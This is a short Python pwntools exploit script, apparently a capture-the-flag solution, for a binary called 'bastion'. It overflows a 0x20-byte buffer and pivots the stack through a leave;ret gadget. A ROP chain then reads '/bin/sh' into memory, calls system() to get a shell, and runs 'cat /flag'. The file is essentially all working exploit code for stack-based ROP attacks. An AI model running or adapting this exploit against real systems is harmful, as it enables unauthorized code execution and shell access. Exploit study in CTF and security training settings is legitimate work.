#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
elf = ELF('./bastion', checksec=False)
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./bastion')

CMD = 0x405040
SCRATCH = CMD + 0x90
POP_RDI, POP_RSI_R15, POP_RDX, LEAVE = 0x401186, 0x40118b, 0x401192, 0x401512

p.recvuntil(b'$ ')

# 0x20 填满 buf，saved rbp 指向 cmd+0x28，saved ret 换成 leave;ret
payload = b'A' * 0x20 + p64(CMD + 0x28) + p64(LEAVE)
payload += p64(POP_RDI) + p64(0)
payload += p64(POP_RSI_R15) + p64(SCRATCH) + p64(0)
payload += p64(POP_RDX) + p64(0x10)
payload += p64(elf.plt['read'])
payload += p64(POP_RDI) + p64(SCRATCH)
payload += p64(elf.plt['system'])

p.send(payload)
sleep(0.3)
p.send(b'/bin/sh\x00')
sleep(0.3)
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
